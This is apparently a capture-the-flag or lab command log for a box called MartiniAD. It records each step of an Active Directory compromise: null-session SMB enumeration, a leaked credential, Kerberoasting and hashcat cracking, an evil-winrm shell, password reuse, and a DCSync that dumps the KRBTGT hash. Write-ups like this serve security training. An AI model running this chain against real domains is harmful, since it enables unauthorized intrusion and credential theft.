# MartiniAD — Command Log

Target: `10.0.17.19` (DC01.DRY.MARTINI.BARS)

## Reconnaissance
```bash
nmap -T4 -A 10.0.17.19 -oN nmap.txt
```

## Anonymous Access & Enumeration
```bash
nxc smb 10.0.17.19 -u '' -p ''
nxc smb 10.0.17.19 -u '' -p '' --shares
```

## Loot Retrieval (notes share)
```bash
smbclient //10.0.17.19/notes -N
# inside the smbclient prompt:
ls
get notes.txt
exit

cat notes.txt
```
Found credential: `mprice:*martini*`

## Credential Validation
```bash
nxc smb 10.0.17.19 -u 'mprice' -p '*martini*'
nxc smb 10.0.17.19 -u 'mprice' -p '*martini*' --shares
nxc smb 10.0.17.19 -u 'mprice' -p '*martini*' --users
nxc smb 10.0.17.19 -u 'mprice' -p '*martini*' --rid-brute
nxc winrm 10.0.17.19 -u 'mprice' -p '*martini*'
```

## Kerberoasting
```bash
/usr/share/doc/python3-impacket/examples/GetUserSPNs.py DRY.MARTINI.BARS/mprice:'*martini*' -dc-ip 10.0.17.19 -request
```
Got TGS hash for `ATHENA_SVC`.

## Hash Cracking
```bash
hashcat -m 13100 athena.hash /usr/share/wordlists/rockyou.txt
```
Cracked: `ATHENA_SVC:1dirtymartini`

## Validating the Cracked Credential
```bash
nxc winrm 10.0.17.19 -u 'ATHENA_SVC' -p '1dirtymartini'
evil-winrm -i 10.0.17.19 -u ATHENA_SVC -p '1dirtymartini'
# inside the shell:
whoami /all
```

## ACL / DACL Enumeration
```bash
nxc ldap 10.0.17.19 -u 'ATHENA_SVC' -p '1dirtymartini' -M daclread -o TARGET_DN='DC=DRY,DC=MARTINI,DC=BARS' ACTION=read

nxc ldap 10.0.17.19 -u 'ATHENA_SVC' -p '1dirtymartini' -M daclread -o TARGET_DN='CN=athena.t0,CN=Users,DC=DRY,DC=MARTINI,DC=BARS' ACTION=read
```

## Password Reuse Check
```bash
nxc smb 10.0.17.19 -u 'athena.t0' -p '*martini*'
nxc smb 10.0.17.19 -u 'athena.t0' -p '1dirtymartini'
```
Confirmed: `athena.t0:1dirtymartini` → local admin on DC `(Pwn3d!)`

## Domain Compromise — DCSync
```bash
secretsdump.py DRY.MARTINI.BARS/athena.t0:'1dirtymartini'@10.0.17.19 -just-dc-user krbtgt
```

**KRBTGT NT Hash:** `22ebc290e67668629c8d0812662a9c51`

---

## Attack Chain Summary
1. Anonymous SMB null session → found `notes` share
2. `notes.txt` → leaked `mprice:*martini*`
3. RID brute-force enumeration → found `ATHENA_SVC`
4. Kerberoasted `ATHENA_SVC` → cracked `1dirtymartini`
5. Password reuse → same password worked for `athena.t0`
6. `athena.t0` was local admin on the DC → DCSync → KRBTGT hash → full domain compromise
